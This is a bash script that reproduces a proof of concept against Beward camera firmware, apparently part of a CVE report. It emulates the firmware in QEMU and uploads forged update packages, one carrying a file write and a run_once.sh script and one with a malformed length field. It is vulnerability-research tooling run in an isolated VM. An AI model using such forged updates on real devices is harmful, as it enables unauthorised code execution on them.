#!/usr/bin/env bash
# Reproduce the B02-23 PoC from the vendor ZIP: unpack -> build guest initramfs -> forge packages ->
# boot qemu-system-arm -> upload to the live vendor ix3000 -> collect evidence.
#
# Usage (from the report directory, i.e. cve_reports/Beward/B102S__B02-23):
#   bash poc/emu/reproduce.sh <FW_BEWARD_3.1.0.0.3.18.zip> <work_dir> [run_dir]
# Requirements on the Tsinghua server: python3, curl, xz, qemu-system-arm,
#   ~/datasets/kernels/arm_virt/{vmlinuz-6.1.0-50-armmp,modules/*.ko}, outbound HTTPS for 7 pinned packages.
# One QEMU VM at a time; the guest is reachable only through 127.0.0.1 (slirp restrict=on).
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd)
poc=$(dirname "$here")
fw=$1
W=$2
O=${3:-$W/run}
# absolute paths, so that the left-over-VM check below cannot match other tasks' scratch dirs
W=$(cd "$(dirname "$W")" && pwd)/$(basename "$W")
mkdir -p "$(dirname "$O")"
O=$(cd "$(dirname "$O")" && pwd)/$(basename "$O")
if pgrep -a qemu-system | grep -F -- "$W/" >/dev/null; then echo "a VM of $W is still running" >&2; exit 3; fi
rm -rf -- "$W"
mkdir -p "$W/pkgs"
echo '[1/6] runtime packages (pinned sha256)'
bash "$here/fetch_runtime.sh" "$W/pkgs"
echo '[2/6] unpack vendor ZIP + .udx records'
python3 "$poc/unpack_udx.py" "$fw" "$W/unpacked" > "$W/unpack.log"
command grep -E 'zip sha256|== |declared|trailer ok|uImage' "$W/unpack.log"
echo '[3/6] guest initramfs'
python3 "$here/build_initramfs.py" --rootfs "$W/unpacked/rootfs" --pkgs "$W/pkgs" \
    --kmod-dir "$HOME/datasets/kernels/arm_virt/modules" --lab "$here/guest" --out "$W/virt.cpio.gz"
echo '[4/6] forge packages'
python3 "$poc/forge_udx.py" build --out "$W/poc.udx" \
    --record "/tmp/b02_23_written_by_udx=$poc/payload/note.txt" --record "run_once.sh=$poc/payload/run_once.sh"
python3 "$poc/forge_udx.py" build --out "$W/poc_bad_len.udx" \
    --record "/tmp/b02_23_written_by_udx=$poc/payload/note.txt" --record "run_once.sh=$poc/payload/run_once.sh" \
    --set declared_len=99999
python3 "$poc/forge_udx.py" check "$W/poc.udx" "$W/poc_bad_len.udx"
echo '[5/6] boot + PoC (one qemu-system-arm, ~60 s)'
python3 "$here/run_poc.py" --initrd "$W/virt.cpio.gz" --out "$O" --poc "$W/poc.udx" --bad "$W/poc_bad_len.udx" \
    --cmds "$here/guest_cmds.txt"
echo '[6/6] done'
ls -l "$O"
